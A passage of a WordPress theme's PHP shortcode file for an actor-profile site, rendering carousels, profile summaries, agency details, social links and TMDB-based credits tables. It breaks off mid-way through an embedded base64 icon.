<?php
/**
 * Shortcodes
 */

/**
 * ============================================
 * HOME CAROUSEL SHORTCODES
 * ============================================
 * Consider refactoring into ONE dynamic shortcode
 */

function tz_home_carousel_base($atts) {
    $atts = shortcode_atts(['images' => ''], $atts);
    $imgIds = explode(',', $atts['images']);
    $output = '<div class="home-carousel">';
    foreach ($imgIds as $id) {
        $output .= '<div><img src="' . wp_get_attachment_image_url($id, 'medium') . '"></div>';
    }
    return $output . '</div>';
}
add_shortcode('home_carousel', 'tz_home_carousel_base');
add_shortcode('home_carousel_two', 'tz_home_carousel_base');
add_shortcode('home_carousel_three', 'tz_home_carousel_base');
add_shortcode('home_carousel_four', 'tz_home_carousel_base');
add_shortcode('home_carousel_five', 'tz_home_carousel_base');
add_shortcode('home_carousel_six', 'tz_home_carousel_base');
add_shortcode('home_carousel_seven', 'tz_home_carousel_base');
add_shortcode('home_carousel_eight', 'tz_home_carousel_base');

Function popup_anchor_shortcode($atts) {
    $atts = shortcode_atts(
        array(
            'post_id' => '',
            'link_text' => 'Open Popup'
        ), 
        $atts, 
        'popup_anchor'
    );

    if (empty($atts['post_id'])) {
        return '';
    }

    $post_url = get_permalink($atts['post_id']);
    $popup_url = add_query_arg('popup', 'true', $post_url);

    return '<a href="' . esc_url($popup_url) . '" onclick="window.open(this.href, \'popupwindow\', \'width=820,height=487\'); return false;">' . esc_html($atts['link_text']) . '</a>';
}
add_shortcode('popup_anchor', 'popup_anchor_shortcode');

function edit_profile_shortcode($atts) {
    // Default attributes
    $atts = shortcode_atts(array(
        'tab' => 'personal',  // personal, images, media, casting
        'subtab' => '',       // video, audio (only for media tab)
        'text' => 'Edit your profile',
        'class' => 'edit-profile-link'
    ), $atts, 'edit_profile');
    
    // Base profile URL - update with your actual profile page URL
    $profile_url = get_permalink(get_page_by_path('edit-profile')); // Update with your profile page slug
    
    if (!$profile_url) {
        // Fallback URL if page not found
        $profile_url = home_url('/edit-profile/');
    }
    
    // Build the URL with tab parameter
    $url = add_query_arg('tab', sanitize_text_field($atts['tab']), $profile_url);
    
    // Add subtab parameter if provided (only relevant for media tab)
    if (!empty($atts['subtab']) && $atts['tab'] === 'media') {
        $url = add_query_arg('subtab', sanitize_text_field($atts['subtab']), $url);
    }
    
    // Create the link HTML
    $output = sprintf(
        '<a href="%s" class="%s" data-tab="%s"%s>%s</a>',
        esc_url($url),
        esc_attr($atts['class']),
        esc_attr($atts['tab']),
        !empty($atts['subtab']) ? ' data-subtab="' . esc_attr($atts['subtab']) . '"' : '',
        esc_html($atts['text'])
    );
    
    return $output;
}
add_shortcode('edit_profile', 'edit_profile_shortcode');

/**
 * Shortcode to manually load profile edit scripts on any page
 */
function profile_edit_shortcode($atts) {
    $atts = shortcode_atts(array(
        'user_id' => get_current_user_id(),
        'features' => 'all', // all, images, audio, video, basic
    ), $atts);
    
    // Enqueue scripts for this shortcode
    add_action('wp_footer', function() use ($atts) {
        enqueue_profile_edit_scripts();
        
        // Add custom initialization for shortcode
        echo '
        <script>
        jQuery(document).ready(function($) {
            // Initialize profile edit for shortcode
            if (typeof window.profileEditShortcodes === "undefined") {
                window.profileEditShortcodes = [];
            }
            
            window.profileEditShortcodes.push(' . json_encode($atts) . ');
            
            // Trigger initialization
            $(document).trigger("profile-edit:shortcode-init", ' . json_encode($atts) . ');
        });
        </script>
        ';
    });
    
    return '<div class="profile-edit-container" data-user-id="' . esc_attr($atts['user_id']) . '" data-features="' . esc_attr($atts['features']) . '"></div>';
}
add_shortcode('profile_edit', 'profile_edit_shortcode');

function custom_youtube_embed($atts) {
    $atts = shortcode_atts(['url' => ''], $atts);
    if (empty($atts['url'])) return '';
    
    // Get embed HTML
    $embed_html = wp_oembed_get($atts['url']);
    
    // Remove fixed width/height and make responsive
    $embed_html = preg_replace('/width="\d+"/', 'width="100%"', $embed_html);
    $embed_html = preg_replace('/height="\d+"/', 'height="400"', $embed_html); // Set base height
    
    // Add style attribute for responsiveness
    $embed_html = preg_replace('/<iframe/', '<iframe style="width:100%;height:auto;min-height:400px;"', $embed_html);
    
    // Wrap in responsive container
    return '<div class="responsive-youtube-wrapper">' . $embed_html . '</div>';
}
add_shortcode('youtube_embed', 'custom_youtube_embed');

add_shortcode( 'author_tagline', function( $atts ) {

    // Allow optional ID attribute
    $atts = shortcode_atts(
        [
            'id' => 0,
        ],
        $atts,
        'author_tagline'
    );

    $author_id = 0;

    // 1. If an explicit ID is supplied, use it
    if ( ! empty( $atts['id'] ) ) {
        $author_id = (int) $atts['id'];

    // 2. If viewing an author archive, use the queried author
    } elseif ( is_author() ) {
        $author_id = get_queried_object_id();

    // 3. If inside the loop, use the post author
    } elseif ( in_the_loop() ) {
        $author_id = get_the_author_meta( 'ID' );
    }

    // 4. Bail if we still don't have a valid author
    if ( ! $author_id ) {
        return '';
    }

    // 5. Fetch tagline
    $tagline = get_user_meta( $author_id, 'user_tagline', true );

    if ( ! $tagline ) {
        return '';
    }

    // 6. Return sanitized markup
    return '<p class="author-profile-tagline">' . esc_html( $tagline ) . '</p>';
});

function custom_post_slider_shortcode( $atts ) {
    // 1. Define attributes and defaults
    $atts = shortcode_atts( array(
        'tag' => 'featured', // Default tag
        'limit' => 5,           // Default number of posts
    ), $atts, 'post_slider' );

    // 2. Set up WP_Query args using the shortcode attributes
    $args = array(
        'post_type'      => 'post',
        'posts_per_page' => (int) $atts['limit'],
        'meta_query' => [
        	['key' => '_is_featured', 'value' => '1']
    	],
    );
    $query = new WP_Query($args);

    // 3. Start output buffering to capture the HTML
    ob_start();

    // 4. Insert your original HTML and PHP loop
    ?>
    <div class="slider-container" data-featured="<?php echo get_the_ID(); ?>">
        <div class="fullscreen-slider">
            <?php
            if ($query->have_posts()) :
                while ($query->have_posts()) : $query->the_post();
                    $image_url = get_the_post_thumbnail_url(get_the_ID(), 'full');
	            	$descriptor = '<p>' . get_post_meta( get_the_ID(), '_featured_tagline', true ) . '</p>';

            ?>
            <div class="slide">
                <div class="slide-image">
                    <img src="<?php echo esc_url($image_url); ?>" alt="<?php the_title_attribute(); ?>">
                </div>
                <div class="slide-content">
                    <h2><?php the_title(); ?></h2>
					<?php echo $descriptor; ?>
                    <a href="<?php the_permalink(); ?>"><button class="wp-element-button">Read</button></a>
                </div>
            </div>
            <?php
                endwhile;
                wp_reset_postdata();
            else :
                echo '<p>No posts found with the tag: ' . esc_html($atts['tag']) . '</p>';
            endif;
            ?>
        </div>
    </div>
    <?php
    // 5. Get the content from the buffer and return it
    return ob_get_clean();
}
// 6. Register the shortcode
add_shortcode( 'post_slider', 'custom_post_slider_shortcode' );

function display_profile_featured_image_shortcode() {
    if (is_author() || is_page('profile')) { // Ensure it only shows on author or profile pages
    	$current_user_id = get_current_user_id();
        $user_id = get_the_author_meta('ID'); // Get the current author's user ID

        $profile_image_id = get_user_meta($user_id, 'profile_featured_image', true); // Retrieve the image ID
		// echo '$current_user_id = ' . $current_user_id . '. $user_id = ' . $user_id . '. $profile_image_id = ' . $profile_image_id; 
        if ($profile_image_id) {
            $image_url = wp_get_attachment_url($profile_image_id, 'full'); // Get image URL
            return '<img src="' . esc_url($image_url) . '" alt="Profile Featured Image" class="profile-featured-image">';
        } else {
			if ($user_id === $current_user_id) {
				$new_media_url = home_url('/dj/wp-admin/media-new.php');
				return '<p>No featured profile image. <a href="' . $new_media_url . '">Click here to add one.</a></p>';
			} else {
				return ''; // Don't display anything for other users
			}
        }
    }
}
add_shortcode('profile_featured_image', 'display_profile_featured_image_shortcode');

function author_profile_shortcode() {
    if (!is_author() && !is_single()) return '';

    $author_id = get_query_var('author');
    if (!$author_id) return '<p>No author profile found.</p>';

    $current_user_id = get_current_user_id();
    $is_own_profile  = is_user_logged_in() && $current_user_id == $author_id;

    /* === FETCH META === */
    $gender             = get_the_author_meta('gender', $author_id);
    $height_ft          = get_the_author_meta('height_ft', $author_id);
    $height_in          = get_the_author_meta('height_in', $author_id);
    $height_cm          = get_the_author_meta('height_cm', $author_id);
    $nationality        = get_the_author_meta('nationality', $author_id) ?: 'United Kingdom';
    $playing_age_from   = get_the_author_meta('playing_age_from', $author_id);
    $playing_age_to     = get_the_author_meta('playing_age_to', $author_id);
    $passport_issuer    = get_the_author_meta('passport_issuer', $author_id);
    $passport_expiration= get_the_author_meta('passport_expiration', $author_id);
    $dbs_basic          = get_the_author_meta('dbs_basic', $author_id);
    $dbs_standard       = get_the_author_meta('dbs_standard', $author_id);
    $dbs_enhanced       = get_the_author_meta('dbs_enhanced', $author_id);
    $uk_drivers_license = get_the_author_meta('uk_drivers_license', $author_id);

    /* === DEFINE WHAT COUNTS AS "AT A GLANCE" DATA === */
    $glance_data = [
        'Gender'        => $gender,
        'Height'        => ($height_ft && $height_in),
        'Playing age'   => ($playing_age_from && $playing_age_to),
        'Nationality'   => $nationality,
        'Passport'      => $passport_expiration,
        'DBS Check'     => ($dbs_basic || $dbs_standard || $dbs_enhanced),
        'Driving licence' => $uk_drivers_license,
    ];

    $has_glance_data = array_filter($glance_data);

    /* === HIDE ENTIRE SECTION FROM VISITORS IF EMPTY === */
    if (!$has_glance_data && !$is_own_profile) {
        return '';
    }

    /* === BUILD MISSING LIST FOR REMINDER === */
    $missing = [];
    foreach ($glance_data as $label => $value) {
        if (empty($value)) {
            $missing[] = $label;
        }
    }

    /* === REMINDER SNOOZE LOGIC (21 DAYS) === */
    $last_dismissed = (int) get_user_meta($author_id, '_glance_reminder_dismissed', true);
    $show_reminder  = !$last_dismissed || (time() - $last_dismissed) > (21 * DAY_IN_SECONDS);

    ob_start(); ?>

    <div class="author-profile">
        <div class="author-profile-summary">
            <h3><?php echo esc_html(get_the_author_meta('display_name', $author_id)); ?> at a glance</h3>

            <?php if ($is_own_profile && $missing && $show_reminder) : ?>
                <p class="own_profile notice">
                    <strong>Profile reminder</strong><br>
                    Missing: <?php echo esc_html(implode(', ', $missing)); ?><br>
                    [edit_profile tab="personal" class="btn btn-primary"]
                    <span class="dismiss-glance"
                          data-nonce="<?php echo wp_create_nonce('dismiss_glance'); ?>">
                        Dismiss
                    </span>
                </p>
            <?php endif; ?>

            <?php if ($has_glance_data) : ?>
            <ul class="wp-block-list">
                <?php if ($gender) : ?><li>Gender: <?php echo esc_html($gender); ?></li><?php endif; ?>
                <?php if ($height_ft && $height_in) : ?>
                    <li>Height: <?php echo esc_html("$height_ft' $height_in\" ($height_cm cm)"); ?></li>
                <?php endif; ?>
                <?php if ($playing_age_from && $playing_age_to) : ?>
                    <li>Playing age: <?php echo esc_html("$playing_age_from to $playing_age_to"); ?></li>
                <?php endif; ?>
                <?php if ($nationality) : ?><li>Nationality: <?php echo esc_html($nationality); ?></li><?php endif; ?>
            </ul>
            <?php endif; ?>

        </div>
    </div>

<?php
    return ob_get_clean();
}
add_shortcode('author_profile', 'author_profile_shortcode');

function display_credits_tabs() {
    $author_id = get_the_author_meta('ID');
    $current_user_id = get_current_user_id();
	
    $json_url = wp_upload_dir()['baseurl'] . '/credits_' . $author_id . '.json';
	$json_data = @file_get_contents($json_url);
	//print_r($json_data);
	if ($json_data === false) {
		// Handle the error â€“ file not found, log or fallback
		error_log("JSON file not found or unreadable: $json_url");
		$json_data = '{}'; // fallback to empty JSON
		$credits = '';
	} else {
		// Continue using $json_data
		$credits = json_decode($json_data, true);
	}


    if (!$credits) {
		if ($author_id === $current_user_id) {
			return '<p>Awaiting credits data . . .</p>';
		} else {
			return ''; // Don't display anything for other users
		}
    }

    ob_start(); ?><div class="credits-container tabs tabs-style-topline">
	<h3>Credits</h3>
        <nav class="credits-tabs"><ul><?php foreach ($credits['tabs'] as $index => $tab): 
                $tab_id = strtolower(str_replace(' ', '-', $tab['name'])); 
            ?><li class="credits-li <?php echo $index === 0 ? 'tab-current' : ''; ?>"><a><span class="credits-tab <?php echo $index === 0 ? 'active' : ''; ?>" data-tab="tab-<?php echo esc_attr($tab_id); ?>"><?php echo esc_html($tab['name']); ?></span></a></li><?php endforeach; ?></ul></nav>
        <div class="credits-content"><?php foreach ($credits['tabs'] as $index => $tab): 
                $tab_id = strtolower(str_replace(' ', '-', $tab['name'])); 
                $tab_key = $tab['name'];  
            ?><div class="credits-panel <?php echo $index === 0 ? 'active' : ''; ?>" id="tab-<?php echo esc_attr($tab_id); ?>"><table>
                        <thead>
                            <tr>
                                <th>Title</th>
                                <th>Date</th>
                                <th>Role</th>
                                <th>Company</th>
                                <th>Director</th>
                            </tr>
                        </thead>
                        <tbody><?php 
                            if (isset($credits['credits'][$tab_key])): 
                                $entries = $credits['credits'][$tab_key];
                                foreach ($entries as $entry): ?><tr>
                                        <td class="titled" title="<?php echo esc_html($entry['title']); ?>"><?php echo esc_html($entry['title']); ?></td>
                                        <td class="centered" title="<?php echo esc_html($entry['date']); ?>"><div class="celldatetext">Date</div><div class="celldate"><?php echo esc_html($entry['date']); ?></div></td>
                                        <td class="roled" title="<?php echo esc_html($entry['role']); ?>"><div class="rolledtext">Role</div><div class="rolled"><?php echo esc_html($entry['role']); ?></div></td>
                                        <td class="companyd" title="<?php echo esc_html($entry['company']); ?>"><div class="acompanydtext">Company</div><div class="acompanyd"><?php echo esc_html($entry['company']); ?></div></td>
                                        <td class="directord" title="<?php echo esc_html($entry['director']); ?>"><div class="directordtext">Director</div><div class="director"><?php echo esc_html($entry['director']); ?></div></td>
                                    </tr><?php endforeach; 
                            else: ?><tr><td colspan="5">No credits available for this tab.</td></tr><?php endif; ?></tbody>
                    </table>
                </div><?php endforeach; ?></div>
    </div>

    <script src="<?php echo get_stylesheet_directory_uri() . '/js/'; ?>credits-tabs.js"></script><?php
    return ob_get_clean();
}
add_shortcode('credits_tabs', 'display_credits_tabs');

function display_imdb_credits_tabs() {
	// Check if user is admin
    if (!current_user_can('administrator')) {
        //return '';
    }

    $author_id = get_the_author_meta('ID');
    $current_user_id = get_current_user_id();
    
    // Check for both possible file names
    $json_file = 'imdb_credits_' . $author_id . '.json';
    $json_url = wp_upload_dir()['baseurl'] . '/' . $json_file;
    $json_path = wp_upload_dir()['basedir'] . '/' . $json_file;
    
    // Try to get the JSON data
    if (file_exists($json_path)) {
        $json_data = file_get_contents($json_path);
    } else {
        // Try remote fetch as fallback
        $json_data = @file_get_contents($json_url);
    }
    
    if ($json_data === false) {
        if ($author_id === $current_user_id) {
            return '<p class="own_profile">If you appear on TMDB, ' . do_shortcode( '[edit_profile tab="personal" class="btn btn-primary"]' ) . ' . Your credits will appear here.</p>';
        } else {
            return ''; // Don't display anything for other users
        }
    }
    
    $data = json_decode($json_data, true);
    
    if (!$data || !isset($data['movies']) || !isset($data['tv_shows'])) {
        if ($author_id === $current_user_id) {
            return '<p>Invalid or incomplete IMDb credits data.</p>';
        } else {
            return '';
        }
    }
    
    // Global UTF-8 + whitespace sanitization
    array_walk_recursive($data, function (&$value) {
        if (is_string($value)) {
            // Trim whitespace and ensure valid UTF-8
            $value = trim($value);
            $value = mb_convert_encoding($value, 'UTF-8', 'UTF-8');
        }
    });

    ob_start(); ?>
<?php
	$tmdb_url = get_user_meta($author_id, 'tmdb', true);
	if ($tmdb_url) {
?>
    <div class="imdb-credits-container">
        <h3>TMDB Credits</h3>
        <?php if (isset($data['name'])): ?>
            <div class="imdb-actor-info">
				<h4><a href="<?php echo $tmdb_url; ?>"><?php echo esc_html($data['name']); ?></a>
                <?php if (isset($data['credits_summary'])): ?>
                    <span class="imdb-summary">
                        <?php 
                        $summary_parts = [];
                        if (isset($data['credits_summary']['movies'])) {
                            $summary_parts[] = $data['credits_summary']['movies'] . ' movies';
                        }
                        if (isset($data['credits_summary']['tv_shows'])) {
                            $summary_parts[] = $data['credits_summary']['tv_shows'] . ' TV shows';
                        }
                        echo esc_html(implode(', ', $summary_parts));
                        ?>
                    </span>
                <?php endif; ?>
					<div class="tmdb-attribution">
						<a href="https://www.themoviedb.org/"
						 target="_blank"
						 rel="noopener noreferrer"
						 aria-label="Data provided by The Movie Database"
						 class="tmdb-link">
							<span class="tmdb-text">Data by</span>
							<svg alt="TMDB" class="h-4 inline" xmlns="http://www.w3.org/2000/svg" width="30" height="30" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 185.04 133.4"><defs><style>.cls-1{fill:url(#linear-gradient);}</style><linearGradient id="linear-gradient" y1="66.7" x2="185.04" y2="66.7" gradientUnits="userSpaceOnUse"><stop offset="0" stop-color="#90cea1"/><stop offset="0.56" stop-color="#3cbec9"/><stop offset="1" stop-color="#00b3e5"/></linearGradient></defs><title>TMDB</title><g id="Layer_2" data-name="Layer 2"><g id="Layer_1-2" data-name="Layer 1"><path class="cls-1" d="M51.06,66.7h0A17.67,17.67,0,0,1,68.73,49h-.1A17.67,17.67,0,0,1,86.3,66.7h0A17.67,17.67,0,0,1,68.63,84.37h.1A17.67,17.67,0,0,1,51.06,66.7Zm82.67-31.33h32.9A17.67,17.67,0,0,0,184.3,17.7h0A17.67,17.67,0,0,0,166.63,0h-32.9A17.67,17.67,0,0,0,116.06,17.7h0A17.67,17.67,0,0,0,133.73,35.37Zm-113,98h63.9A17.67,17.67,0,0,0,102.3,115.7h0A17.67,17.67,0,0,0,84.63,98H20.73A17.67,17.67,0,0,0,3.06,115.7h0A17.67,17.67,0,0,0,20.73,133.37Zm83.92-49h6.25L125.5,49h-8.35l-8.9,23.2h-.1L99.4,49H90.5Zm32.45,0h7.8V49h-7.8Zm22.2,0h24.95V77.2H167.1V70h15.35V62.8H167.1V56.2h16.25V49h-24ZM10.1,35.4h7.8V6.9H28V0H0V6.9H10.1ZM39,35.4h7.8V20.1H61.9V35.4h7.8V0H61.9V13.2H46.75V0H39Zm41.25,0h25V28.2H88V21h15.35V13.8H88V7.2h16.25V0h-24Zm-79,49H9V57.25h.1l9,27.15H24l9.3-27.15h.1V84.4h7.8V49H29.45l-8.2,23.1h-.1L13,49H1.2Zm112.09,49H126a24.59,24.59,0,0,0,7.56-1.15,19.52,19.52,0,0,0,6.35-3.37,16.37,16.37,0,0,0,4.37-5.5A16.91,16.91,0,0,0,146,115.8a18.5,18.5,0,0,0-1.68-8.25,15.1,15.1,0,0,0-4.52-5.53A18.55,18.55,0,0,0,133.07,99,33.54,33.54,0,0,0,125,98H113.29Zm7.81-28.2h4.6a17.43,17.43,0,0,1,4.67.62,11.68,11.68,0,0,1,3.88,1.88,9,9,0,0,1,2.62,3.18,9.87,9.87,0,0,1,1,4.52,11.92,11.92,0,0,1-1,5.08,8.69,8.69,0,0,1-2.67,3.34,10.87,10.87,0,0,1-4,1.83,21.57,21.57,0,0,1-5,.55H121.1Zm36.14,28.2h14.5a23.11,23.11,0,0,0,4.73-.5,13.38,13.38,0,0,0,4.27-1.65,9.42,9.42,0,0,0,3.1-3,8.52,8.52,0,0,0,1.2-4.68,9.16,9.16,0,0,0-.55-3.2,7.79,7.79,0,0,0-1.57-2.62,8.38,8.38,0,0,0-2.45-1.85,10,10,0,0,0-3.18-1v-.1a9.28,9.28,0,0,0,4.43-2.82,7.42,7.42,0,0,0,1.67-5,8.34,8.34,0,0,0-1.15-4.65,7.88,7.88,0,0,0-3-2.73,12.9,12.9,0,0,0-4.17-1.3,34.42,34.42,0,0,0-4.63-.32h-13.2Zm7.8-28.8h5.3a10.79,10.79,0,0,1,1.85.17,5.77,5.77,0,0,1,1.7.58,3.33,3.33,0,0,1,1.23,1.13,3.22,3.22,0,0,1,.47,1.82,3.63,3.63,0,0,1-.42,1.8,3.34,3.34,0,0,1-1.13,1.2,4.78,4.78,0,0,1-1.57.65,8.16,8.16,0,0,1-1.78.2H165Zm0,14.15h5.9a15.12,15.12,0,0,1,2.05.15,7.83,7.83,0,0,1,2,.55,4,4,0,0,1,1.58,1.17,3.13,3.13,0,0,1,.62,2,3.71,3.71,0,0,1-.47,1.95,4,4,0,0,1-1.23,1.3,4.78,4.78,0,0,1-1.67.7,8.91,8.91,0,0,1-1.83.2h-7Z"/></g></g></svg>
						  <!-- Tooltip -->
							<span class="tmdb-tooltip">
								<strong>Powered by TMDB</strong><br>
								Film &amp; TV data from The Movie Database API
								<span class="tmdb-tooltip-note">
									Not guaranteed current or accurate.<br>
									Not endorsed by TMDB.
								</span>
							</span>
						</a>
					</div>
				</h4>
		</div>
        <?php endif; ?>
        
        <div class="imdb-tabs tabs tabs-style-topline">
            <nav class="imdb-tabs-nav">
                <ul>
                    <li class="imdb-tab-item tab-current">
                        <a href="#" class="imdb-tab-link active" data-tab="movies">
                            <span>Movies</span>
                            <?php if (isset($data['credits_summary']['movies'])): ?>
                                <span class="tab-count">(<?php echo esc_html($data['credits_summary']['movies']); ?>)</span>
                            <?php endif; ?>
                        </a>
                    </li>
                    <li class="imdb-tab-item">
                        <a href="#" class="imdb-tab-link" data-tab="tv-shows">
                            <span>TV Shows</span>
                            <?php if (isset($data['credits_summary']['tv_shows'])): ?>
                                <span class="tab-count">(<?php echo esc_html($data['credits_summary']['tv_shows']); ?>)</span>
                            <?php endif; ?>
                        </a>
                    </li>
                </ul>
            </nav>
            
            <div class="imdb-tabs-content">
                <!-- Movies Tab -->
                <div class="imdb-tab-panel active" id="movies-tab">
                    <table class="imdb-credits-table">
                        <thead>
                            <tr>
                                <th>Title</th>
                                <th>Year</th>
                                <th>Character</th>
                                <th>Popularity
									<span class="th-info">
										<button type="button"
												class="th-info-btn"
												aria-describedby="popularity-info"
												aria-label="What does popularity mean?">
											?
											<span id="popularity-info" class="th-tooltip">
												<strong>Popularity score</strong>
												<span class="tooltip-text">
													This reflects <strong>current activity on TMDB</strong>, not quality.
													It combines page views, watchlists, ratings, and release recency.
												</span>
											</span>
										</button>
									</span>
								</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php if (!empty($data['movies'])): ?>
                                <?php foreach ($data['movies'] as $movie): ?>
                                    <tr>
                                        <td class="imdb-title" title="<?php echo esc_attr($movie['title']); ?>">
                                            <?php if (!empty($movie['tmdb_id'])): ?>
                                                <a href="https://www.themoviedb.org/movie/<?php echo esc_attr($movie['tmdb_id']); ?>" target="_blank" rel="noopener noreferrer">
                                                    <?php echo esc_html($movie['title']); ?>
                                                </a>
                                            <?php else: ?>
                                                <?php echo esc_html($movie['title']); ?>
                                            <?php endif; ?>
                                        </td>
                                        <td class="imdb-year centered">
                                            <?php 
                                            if (!empty($movie['year'])) {
                                                echo esc_html($movie['year']);
                                            } elseif (!empty($movie['status']) && $movie['status'] === 'upcoming') {
                                                echo 'Upcoming';
                                            } else {
                                                echo '—';
                                            }
                                            ?>
                                        </td>
                                        <td class="imdb-character"><?php echo !empty($movie['character']) ? esc_html($movie['character']) : '—'; ?></td>
                                        <td class="imdb-popularity centered">
                                            <?php if (!empty($movie['popularity'])): ?>
                                                <?php echo number_format($movie['popularity'], 1); ?>
                                            <?php else: ?>
                                                —
                                            <?php endif; ?>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                            <?php else: ?>
                                <tr><td colspan="4">No movie credits available.</td></tr>
                            <?php endif; ?>
                        </tbody>
                    </table>
                </div>
                
                <!-- TV Shows Tab -->
                <div class="imdb-tab-panel" id="tv-shows-tab">
                    <table class="imdb-credits-table">
                        <thead>
                            <tr>
                                <th>Show Title</th>
                                <th>Character</th>
                                <th>Episodes</th>
                                <th>Years</th>
                            </tr>
                        </thead>
                        <tbody>
                            <?php if (!empty($data['tv_shows'])): ?>
                                <?php foreach ($data['tv_shows'] as $show): ?>
                                    <tr>
                                        <td class="imdb-title" title="<?php echo esc_attr($show['show_title']); ?>">
                                            <?php if (!empty($show['tmdb_id'])): ?>
                                                <a href="https://www.themoviedb.org/tv/<?php echo esc_attr($show['tmdb_id']); ?>" target="_blank" rel="noopener noreferrer">
                                                    <?php echo esc_html($show['show_title']); ?>
                                                </a>
                                            <?php else: ?>
                                                <?php echo esc_html($show['show_title']); ?>
                                            <?php endif; ?>
                                        </td>
                                        <td class="imdb-character"><?php echo !empty($show['character']) ? esc_html($show['character']) : '—'; ?></td>
                                        <td class="imdb-episodes centered"><?php echo !empty($show['episode_count']) ? esc_html($show['episode_count']) : '—'; ?></td>
                                        <td class="imdb-years centered">
                                            <?php 
                                            $years = [];
                                            if (!empty($show['first_year']) && is_numeric($show['first_year'])) {
                                                $years[] = $show['first_year'];

                                                // Only add last_year if it's also a valid year
                                                if (!empty($show['last_year']) && is_numeric($show['last_year'])) {
                                                    $years[] = $show['last_year'];
                                                }
                                                
                                                // Display the year range
                                                echo esc_html(implode(' – ', $years));
                                            } elseif (!empty($show['status']) && $show['status'] === 'upcoming') {
                                                echo 'Upcoming';
                                            } else {
                                                echo '—';
                                            }
                                            ?>
                                        </td>
                                    </tr>
                                <?php endforeach; ?>
                            <?php else: ?>
                                <tr><td colspan="4">No TV show credits available.</td></tr>
                            <?php endif; ?>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>
    </div>    
<?php
				   }
	
    return ob_get_clean();
}
add_shortcode('imdb_credits_tabs', 'display_imdb_credits_tabs');

function author_bases_shortcode() {
    $author_id = get_the_author_meta('ID');
    $base1 = get_the_author_meta('base1', $author_id);
    $base2 = get_the_author_meta('base2', $author_id);
    $base3 = get_the_author_meta('base3', $author_id);

    $output = '<div class="author-bases">';
    if ($base1) {
        $output .= '<span>' . $base1 . '</span>';
    }
	if ($base2 ) {
		$output .= ' &bull; ';
	}
    if ($base2) {
        $output .= '<span>' . $base2 . '</span>';
    }
	if ($base3 ) {
		$output .= ' &bull; ';
	}
    if ($base3) {
        $output .= '<span>' . $base3 . '</span>';
    }
    $output .= '</div>';

    return $output;
}
add_shortcode('author_bases', 'author_bases_shortcode');

function author_rep_shortcode() {
    $author_id = get_the_author_meta('ID');
    $rep_contact = get_the_author_meta('rep_contact', $author_id);
    $rep_agency = get_the_author_meta('rep_agency', $author_id);
    $rep_phone = get_the_author_meta('rep_phone', $author_id);
    $rep_email = get_the_author_meta('rep_email', $author_id);
    $rep_logo = get_the_author_meta('rep_logo', $author_id);


    $output = '';
    if ($rep_logo) {
        $output .= '<img src="' . esc_url($rep_logo) . '" alt="' . $rep_agency . '">';
    }
    if ($rep_agency) {
        $output .= '<p>' . $rep_agency . '</p>';
    }
    if ($rep_contact) {
        $output .= '<p>' . $rep_contact . '</p>';
    }
    if ($rep_phone) {
        $output .= '<span>' . $rep_phone . '</span>';
    }
	if ($rep_phone && $rep_email ) {
		$output .= ' &bull; ';
	}
    if ($rep_email) {
        $output .= '<span>' . esc_html($rep_email) . '</span>';
    }
	
	if ( $output != '' ) {
		$open = '<div class="author-rep">';
		$output = $open . $output . '</div>';
	}
    return $output;
}
add_shortcode('author_rep', 'author_rep_shortcode');

function author_social_links_shortcode() {
    $author_id = get_the_author_meta('ID');
    $facebook = get_the_author_meta('facebook', $author_id);
    $bsky = get_the_author_meta('bsky', $author_id);
    $imdb = get_the_author_meta('imdb', $author_id);
    $tmdb = get_the_author_meta('tmdb', $author_id);
    $twitter = get_the_author_meta('twitter', $author_id);
    $spotlight = get_the_author_meta('spotlight', $author_id);
    $backstage = get_the_author_meta('backstage', $author_id);
    $instagram = get_the_author_meta('instagram', $author_id);
    $tiktok = get_the_author_meta('tiktok', $author_id);
    $linkedin = get_the_author_meta('linkedin', $author_id);
    $youtube = get_the_author_meta('youtube', $author_id);

    $output = '';
    if ($spotlight) {
        $output .= '<a href="' . esc_url($spotlight) . '" class="wp-block-social-link-anchor"><svg class="sonetsvg" width="30" height="30" id="Layer_1" data-name="Layer 1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 1080 1080"><title>spotlight</title><image width="1075" height="1074" transform="translate(3 3)" xlink:href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAABDMAAAQyCAYAAAC1a7QeAAAACXBIWXMAAAsSAAALEgHS3X78AAAgAElEQVR4Xuy9V7htz1HYWXXv/f8leJgHMBlMEFEIkJBQQCiBJFAiGmOMzZAzxoQhYxMMBmOyZWMYTM4ISWQMmJlhDIONweRg4hCNjedlPiM/DD0Pa/Xqit3Va699zj7n1O/77l3d1dXV1dW9915dZ+1zsJQCSZIkSZLcTv6nV/7/1k96hAIIBQAQsSkguRBxT46kPJLToYZEdQ29Kvpvfx62kiRJkiTJDQYzmZEkSZIkN4tXe+X/t8CamCiA0BIVyzm+lS0dO5kBIBIPByU5wsmME/VM8Q6b/+3Pwr2SJEmSJLlGMpmRJEmSJNfM677yfylWQoImII5rJ8kMmdM4IWnhycPJDIBdyYeO6CR7CjK/v/jTUI8kSZIkSc5IJjOSJEmS5Ew86pX+sKgnJ1A/OWElIrwnK05tv9ivmZyoZ4ojNiM6K6G5rDp/8SczlpMkSZIkmeXBSCFJkiRJEp83e6XfJU9VAPDERE0uNIo64+KwnXJq+21kdyLjHBQAQIBXfW22rDYI8Bd/fG2eJkmSJMmNJp/MSJIkSZIBj3ml3ywyWVGTEP7XOZoOa0fs9Inb1+1y7LmvmiApj+RIyiN56GkGAG5rhKF7UkIjoHfl80CA//pHU9aSJEmS5E6RT2YkSZIkycpjX+lXivVVjQpuSYFFo3dyRQAoSqeVmx1kJd9+McfnffbTnw1nRvdwoomMgyklmNA4MDh/7XXNbQL/9Q+PGiFJkiRJbi6ZzEiSJEnuFE94pV8oAP7vlYCtTLHOjkedJ9vpl44rEynVT1pf9Hh9LzMzPG2kK+JoJ4+2dwKv9npiiyLAf/mDS/IwSZIkSc5PJjOSJEmSW8dTHvmzxU1WbF/zoPjnwL3Jgvq1Di3FrUU+uYFQNt9wbY2Pe+AjASvHW7xCos5HdCCsNqG4HzW1AvBqr69zXQgAf/77V+FRkiRJklw9mcxIkiRJbjRPfeRPl/bUArIEAE0YLGWAmtbgCY1eUqH1g04fiZWsoGXqZz2F9p/MuJyvmdwIbtVkOGpqUoBN9OpvACp39+e/d5ujkyRJktwVMpmRJEmS3Cie/sifKgD